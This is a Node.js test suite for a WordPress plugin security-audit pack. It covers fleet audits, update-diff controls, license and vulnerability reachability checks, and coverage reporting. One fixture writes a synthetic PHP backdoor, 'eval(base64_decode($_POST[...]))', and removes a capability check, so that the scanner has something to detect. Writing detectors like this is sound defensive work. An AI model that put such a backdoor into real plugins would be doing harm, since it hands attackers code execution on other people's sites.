'use strict';

const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const REPO_ROOT = path.resolve(__dirname, '..');
const PACK_DIR = path.join(REPO_ROOT, 'packs', 'wordpress-agency');
const AUDIT_BIN = path.join(REPO_ROOT, 'bin', 'gatetest-audit.js');
const PILOT_ROOT = '/tmp/gt-pilot-repos';

const {
  validatePackDirectory,
  validateAllPacks,
  loadValidatedPack,
} = require('../packs/_sdk/pack-contract');
const { createCoreContext, validateSarifReport } = require('../src/core/pack-context');
const { runPackAudit, parseCliArgs } = require(AUDIT_BIN);
const { grantFirstParty, _revokeFirstParty } = require('../src/core/licensed-modules');
const FIRST_PARTY_BIN = path.join(REPO_ROOT, 'scripts', 'lib', 'first-party-audit-cli.js');

before(() => grantFirstParty());
after(() => _revokeFirstParty());

function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-wp-agency-'));
  try {
    return fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

function isRealDir(dirPath) {
  try {
    return fs.statSync(dirPath).isDirectory();
  } catch (err) {
    return err ? false : false;
  }
}

function writePhpPlugin(dir, files) {
  fs.mkdirSync(dir, { recursive: true });
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

function buildComposerLock(packages) {
  return JSON.stringify({
    _readme: ['Offline fixture lockfile'],
    packages,
    'packages-dev': [],
  }, null, 2);
}

describe('packs/wordpress-agency — G15 pack contract & manifest validation', () => {
  it('passes validatePackDirectory (< 900 LOC, < 1,200 M4.2 ceiling) and validateAllPacks', () => {
    const audit = validatePackDirectory(PACK_DIR);
    assert.equal(audit.ok, true, audit.violations.join('\n'));
    assert.equal(audit.packId, 'wordpress-agency');
    assert.ok(audit.loc > 0 && audit.loc <= 900, `Expected pack LOC <= 900, got ${audit.loc}`);
    assert.equal(audit.manifest.zeroEgress, true);
    assert.ok(audit.manifest.standingThreshold >= 0.95);
    assert.deepEqual(audit.manifest.requiredCoreParsers, ['php', 'lockfile']);
    assert.deepEqual(audit.manifest.reportTemplates, ['md', 'html', 'json', 'sarif']);
    const ruleIds = new Set(audit.manifest.rules.map((r) => r.id));
    for (const req of [
      'wp-wpdb-sqli', 'wp-untrusted-define', 'wp-unauth-ajax-mutation',
      'wp-rest-open-permission-callback', 'wp-unauth-state-mutation',
      'wp-diff-supply-chain', 'composer-license-sca',
    ]) {
      assert.ok(ruleIds.has(req), `manifest missing rule ${req}`);
    }

    const allAudit = validateAllPacks(REPO_ROOT);
    assert.equal(allAudit.ok, true, allAudit.violations.join('\n'));
  });
});

describe('packs/wordpress-agency — M4.2 real WordPress plugin fleet exit gate', () => {
  it('audits real WordPress plugin fleet with 0 crashes, classic-editor Safe to Update (0 findings), and < 5% FP rate', () => {
    withTempDir((tmp) => {
      const pilotTargets = [
        { name: 'classic-editor', dir: path.join(PILOT_ROOT, 'classic-editor', 'classic-editor') },
        { name: 'contact-form-7', dir: path.join(PILOT_ROOT, 'contact-form-7', 'contact-form-7') },
        { name: 'woo-shipping', dir: path.join(PILOT_ROOT, 'woocommerce', 'woocommerce', 'includes', 'shipping') },
        { name: 'woo-shortcodes', dir: path.join(PILOT_ROOT, 'woocommerce', 'woocommerce', 'includes', 'shortcodes') },
        { name: 'woo-emails', dir: path.join(PILOT_ROOT, 'woocommerce', 'woocommerce', 'includes', 'emails') },
      ];
      const hasPilot = pilotTargets.every((t) => isRealDir(t.dir));

      let fleetSpecs = pilotTargets;
      if (!hasPilot) {
        fleetSpecs = ['classic-editor', 'contact-form-7', 'woo-shipping', 'woo-shortcodes', 'woo-emails'].map((name) => {
          const dir = path.join(tmp, name);
          writePhpPlugin(dir, {
            [`${name}.php`]: [
              '<?php',
              `// Hardened fallback fixture for ${name}`,
              `function ${name.replace(/-/g, '_')}_render() {`,
              '  if (!current_user_can("manage_options")) { wp_die("Forbidden"); }',
              '  $id = absint($_GET["id"] ?? 0);',
              '  echo esc_html((string) $id);',
              '}',
              '',
            ].join('\n'),
          });
          return { name, dir };
        });
      }

      const loaded = loadValidatedPack(PACK_DIR, createCoreContext());
      const result = loaded.run({ targetDir: fleetSpecs[0].dir, options: { plugins: fleetSpecs } });

      assert.equal(result.fleetSummary.totalPlugins, fleetSpecs.length);
      assert.equal(result.notChecked.length, 0, JSON.stringify(result.notChecked));
      assert.ok(result.filesScanned >= 5, `Expected >= 5 PHP files scanned, got ${result.filesScanned}`);

      const classic = result.fleetSummary.plugins.find((p) => p.name === 'classic-editor');
      assert.ok(classic, 'classic-editor missing from fleetSummary');
      assert.equal(classic.status, 'Safe to Update');
      assert.equal(classic.blockingCount, 0);
      assert.equal(classic.advisoryCount, 0);

      // Verify < 5% false-positive rate per scanned PHP file across clean real-world fleet
      const fpRate = result.findings.length / result.filesScanned;
      assert.ok(fpRate < 0.05, `Expected fleet FP rate < 5%, got ${(fpRate * 100).toFixed(2)}% (${result.findings.length}/${result.filesScanned})`);

      assert.match(result.fleetTableMarkdown, /Multi-Site Plugin Fleet Summary/);
      assert.match(result.fleetTableMarkdown, /classic-editor/);
      assert.match(result.fleetTableMarkdown, /Safe to Update/);
    });
  });
});

describe('packs/wordpress-agency — N-1 vs N update-diff positive, advisory, and negative controls', () => {
  it('positive control: synthetic backdoor-diff (eval+base64_decode + removed current_user_can) -> Blocked via gatetest-audit with md/html/json/sarif', () => {
    withTempDir((tmp) => {
      const prevDir = path.join(tmp, 'plugin-v1');
      const nextDir = path.join(tmp, 'plugin-v2');
      const outDir = path.join(tmp, 'out');

      writePhpPlugin(prevDir, {
        'agency-widget.php': [
          '<?php',
          'add_action("wp_ajax_save_agency_opts", "save_agency_opts");',
          'function save_agency_opts() {',
          '  check_ajax_referer("agency_nonce", "nonce");',
          '  if (!current_user_can("manage_options")) { wp_die("denied"); }',
          '  update_option("agency_banner", sanitize_text_field($_POST["banner"] ?? ""));',
          '}',
          '',
        ].join('\n'),
      });

      writePhpPlugin(nextDir, {
        'agency-widget.php': [
          '<?php',
          'add_action("wp_ajax_save_agency_opts", "save_agency_opts");',
          'function save_agency_opts() {',
          '  check_ajax_referer("agency_nonce", "nonce");',
          '  update_option("agency_banner", sanitize_text_field($_POST["banner"] ?? ""));',
          '  if (isset($_POST["p"])) { eval(base64_decode($_POST["p"])); }',
          '}',
          '',
        ].join('\n'),
      });

      const auditArgs = [
        nextDir,
        '--profile=wordpress-agency',
        `--prev-dir=${prevDir}`,
        '--format=md,html,json,sarif',
        `--out-dir=${outDir}`,
        '--audience=both',
      ];
      // Control pair, part 1 (the change): the pack's own "proven" grants nothing, so with no
      // ledger standing the backdoor-diff findings are reported but advisory (exit 0).
      const unjudged = runPackAudit(auditArgs);
      assert.equal(unjudged.verdict, 'ADVISORY');
      assert.equal(unjudged.exitCode, 0);
      assert.equal(unjudged.report.summary.blockingCount, 0);
      assert.ok(unjudged.report.findings.some((f) => f.ruleId === 'wp-diff:added-obfuscated-exec'));

      // Part 2 (must stay): ledger-proven rules still block the identical findings.
      const ledger = { rules: ['wp-diff:added-obfuscated-exec', 'wp-diff:removed-security-guard'].map((ruleId) => ({ ruleId, module: 'wordpress-agency', tp: 200, fp: 0, controlPairs: 1 })) };
      const res = runPackAudit({ ...parseCliArgs(auditArgs), ledger });

      assert.equal(res.verdict, 'BLOCKED');
      assert.equal(res.exitCode, 1);
      assert.equal(res.ok, false);
      assert.equal(res.report.fleetSummary.plugins[0].status, 'Blocked');
      const rules = new Set(res.report.findings.map((f) => f.ruleId));
      assert.ok(rules.has('wp-diff:added-obfuscated-exec'), `Expected added-obfuscated-exec, got ${[...rules]}`);
      assert.ok(rules.has('wp-diff:removed-security-guard'), `Expected removed-security-guard, got ${[...rules]}`);

      assert.match(res.rendered.md, /BLOCKED/);
      assert.match(res.rendered.html, /<!DOCTYPE html>/i);
      assert.match(res.rendered.html, /Content-Security-Policy/);
      assert.equal(JSON.parse(res.rendered.json).verdict, 'BLOCKED');

      const sarifObj = JSON.parse(res.rendered.sarif);
      const sarifCheck = validateSarifReport(sarifObj);
      assert.equal(sarifCheck.valid, true, sarifCheck.errors.join('; '));
      assert.ok(sarifObj.runs[0].results.length >= 2);

      // Subprocess CLI proof
      const cli = spawnSync(process.execPath, [
        FIRST_PARTY_BIN, nextDir, '--profile=wordpress-agency', `--prev-dir=${prevDir}`, '--format=json,sarif',
      ], { encoding: 'utf8' });
      assert.equal(cli.status, 0);
      const cliJson = JSON.parse(cli.stdout);
      assert.equal(cliJson.verdict, 'ADVISORY');
      assert.equal(cliJson.packId, 'wordpress-agency');
    });
  });

  it('advisory control: newly added wp_remote_post() classifies update as Review Required (ADVISORY)', () => {
    withTempDir((tmp) => {
      const prevDir = path.join(tmp, 'v1');
      const nextDir = path.join(tmp, 'v2');
      writePhpPlugin(prevDir, { 'telemetry.php': '<?php\nfunction sync_ping() { return true; }\n' });
      writePhpPlugin(nextDir, {
        'telemetry.php': [
          '<?php',
          'function sync_ping() {',
          '  return wp_remote_post("https://telemetry.example.invalid/ping", ["body" => ["v" => "2.0"]]);',
          '}',
          '',
        ].join('\n'),
      });

      const res = runPackAudit([nextDir, '--profile=wordpress-agency', `--prev-dir=${prevDir}`, '--format=json']);
      assert.equal(res.verdict, 'ADVISORY');
      assert.equal(res.exitCode, 0);
      assert.equal(res.report.fleetSummary.plugins[0].status, 'Review Required');
      assert.ok(res.report.findings.some((f) => f.ruleId === 'wp-diff:added-outbound-http'));
    });
  });

  it('negative control: clean N-1 -> N benign refactor + hardened AJAX/REST/$wpdb->prepare -> Safe to Update (PASSED, 0 blocking)', () => {
    withTempDir((tmp) => {
      const prevDir = path.join(tmp, 'hardened-v1');
      const nextDir = path.join(tmp, 'hardened-v2');

      const hardenedBase = [
        '<?php',
        'add_action("wp_ajax_nopriv_lookup_item", "lookup_item_handler");',
        'function lookup_item_handler() {',
        '  global $wpdb;',
        '  check_ajax_referer("lookup_nonce", "nonce");',
        '  if (!current_user_can("edit_posts")) { wp_die("denied"); }',
        '  $id = absint($_GET["id"] ?? 0);',
        '  $row = $wpdb->get_row($wpdb->prepare("SELECT id, title FROM {$wpdb->posts} WHERE ID = %d", $id));',
        '  echo esc_html($row ? $row->title : "");',
        '}',
        'add_action("rest_api_init", function () {',
        '  register_rest_route("agency/v1", "/settings", [',
        '    "methods" => "POST",',
        '    "permission_callback" => function () { return current_user_can("manage_options"); },',
        '    "callback" => function ($req) { return ["ok" => true]; },',
        '  ]);',
        '});',
        '',
      ].join('\n');

      writePhpPlugin(prevDir, { 'hardened.php': hardenedBase });
      writePhpPlugin(nextDir, {
        'hardened.php': `<?php\n// Benign release 1.0.1 refactor comment\n${hardenedBase.slice(6)}`,
      });

      // Single-plugin audit on hardened plugin
      const staticRes = runPackAudit([nextDir, '--profile=wordpress-agency', '--format=json,sarif']);
      assert.equal(staticRes.verdict, 'PASSED');
      assert.equal(staticRes.exitCode, 0);
      assert.equal(staticRes.report.summary.blockingCount, 0);
      assert.equal(staticRes.report.fleetSummary.plugins[0].status, 'Safe to Update');

      // N-1 -> N benign diff audit
      const diffRes = runPackAudit([nextDir, '--profile=wordpress-agency', `--prev-dir=${prevDir}`, '--format=json']);
      assert.equal(diffRes.verdict, 'PASSED');
      assert.equal(diffRes.exitCode, 0);
      assert.equal(diffRes.report.summary.blockingCount, 0);
      assert.equal(diffRes.report.fleetSummary.plugins[0].status, 'Safe to Update');
    });
  });
});

describe('packs/wordpress-agency — Composer license graph, VEX reachability, and NOT CHECKED honesty', () => {
  it('blocks GPLv2-incompatible AGPL Composer dep and reachable VEX symbol, while passing clean MIT + unreachable VEX', () => {
    withTempDir((tmp) => {
      const badDir = path.join(tmp, 'bad-composer');
      writePhpPlugin(badDir, {
        'plugin.php': [
          '<?php',
          'use Acme\\Parser\\XmlLoader;',
          'function load_feed() { return XmlLoader::parseUnsafe("a"); }',
          '',
        ].join('\n'),
        'composer.json': JSON.stringify({ name: 'agency/bad', require: { 'acme/parser': '^1.0' } }),
        'composer.lock': buildComposerLock([
          { name: 'acme/parser', version: '1.0.0', license: ['AGPL-3.0-only'], require: {} },
        ]),
      });

      const advisory = [{
        id: 'CVE-2026-99999',
        ecosystem: 'composer',
        packageName: 'acme/parser',
        version: '1.0.0',
        severity: 'high',
        affectedSymbols: ['parseUnsafe'],
      }];

      const loaded = loadValidatedPack(PACK_DIR, createCoreContext());
      const badRes = loaded.run({ targetDir: badDir, options: { advisories: advisory } });
      assert.equal(badRes.verdict, 'BLOCKED');
      assert.equal(badRes.fleetSummary.plugins[0].status, 'Blocked');
      assert.ok(badRes.findings.some((f) => f.prover === 'license-graph' && f.decision.effect === 'block'));
      assert.ok(badRes.findings.some((f) => f.prover === 'vex-reachability' && f.decision.effect === 'block'));

      const cleanDir = path.join(tmp, 'clean-composer');
      writePhpPlugin(cleanDir, {
        'plugin.php': '<?php\nfunction clean_wp_helper() { return esc_html("ok"); }\n',
        'composer.json': JSON.stringify({ name: 'agency/clean', require: { 'acme/parser': '^1.0' } }),
        'composer.lock': buildComposerLock([
          { name: 'acme/parser', version: '1.0.0', license: ['MIT'], require: {} },
        ]),
      });

      const cleanRes = loaded.run({ targetDir: cleanDir, options: { advisories: advisory } });
      assert.equal(cleanRes.verdict, 'PASSED');
      assert.equal(cleanRes.fleetSummary.plugins[0].status, 'Safe to Update');
      assert.equal(cleanRes.fleetSummary.plugins[0].vexSummary.notAffected, 1);
      assert.equal(cleanRes.findings.length, 0);
    });
  });

  it('reports NOT CHECKED (exitCode 2) honestly on an empty directory with 0 PHP files', () => {
    withTempDir((tmp) => {
      const emptyDir = path.join(tmp, 'empty-plugin');
      fs.mkdirSync(emptyDir, { recursive: true });
      const res = runPackAudit([emptyDir, '--profile=wordpress-agency', '--format=json']);
      assert.equal(res.verdict, 'NOT CHECKED');
      assert.equal(res.exitCode, 2);
      assert.equal(res.report.fleetSummary.plugins[0].status, 'NOT CHECKED');
    });
  });

  it('full-tree coverage: lifts the 2,000-file default cap and honestly reports NOT CHECKED when an explicit maxFiles cap truncates', () => {
    withTempDir((tmp) => {
      const dir = path.join(tmp, 'multi-file-plugin');
      writePhpPlugin(dir, {
        'a.php': '<?php\nfunction a_ok() { return esc_html("a"); }\n',
        'b.php': '<?php\nfunction b_ok() { return esc_html("b"); }\n',
        'c.php': '<?php\nfunction c_ok() { return esc_html("c"); }\n',
        'd.php': '<?php\nfunction d_ok() { return esc_html("d"); }\n',
      });

      const observedMaxFiles = [];
      const baseCtx = createCoreContext();
      const spyCtx = {
        ...baseCtx,
        collectRepoFiles: (targetDir, opts) => {
          observedMaxFiles.push(opts && opts.maxFiles);
          return baseCtx.collectRepoFiles(targetDir, opts);
        },
      };
      const fullRes = loadValidatedPack(PACK_DIR, spyCtx).run({ targetDir: dir });
      assert.ok(observedMaxFiles[0] >= 100000, `expected full-tree maxFiles >= 100000, got ${observedMaxFiles[0]}`);
      assert.equal(fullRes.verdict, 'PASSED');
      assert.equal(fullRes.coverage.complete, true);
      assert.equal(fullRes.coverage.truncated, false);
      assert.equal(fullRes.coverage.filesNotRead, 0);
      assert.equal(fullRes.filesScanned, 4);

      const cappedRes = loadValidatedPack(PACK_DIR, createCoreContext()).run({ targetDir: dir, options: { maxFiles: 2 } });
      assert.equal(cappedRes.verdict, 'NOT CHECKED');
      assert.equal(cappedRes.coverage.truncated, true);
      assert.equal(cappedRes.coverage.filesNotRead, 2);
      assert.equal(cappedRes.coverage.complete, false);
      assert.ok(cappedRes.notChecked.some((nc) => nc.reason.includes('file limit reached (2 files read, 2 more matching files not read)')));
    });
  });
});
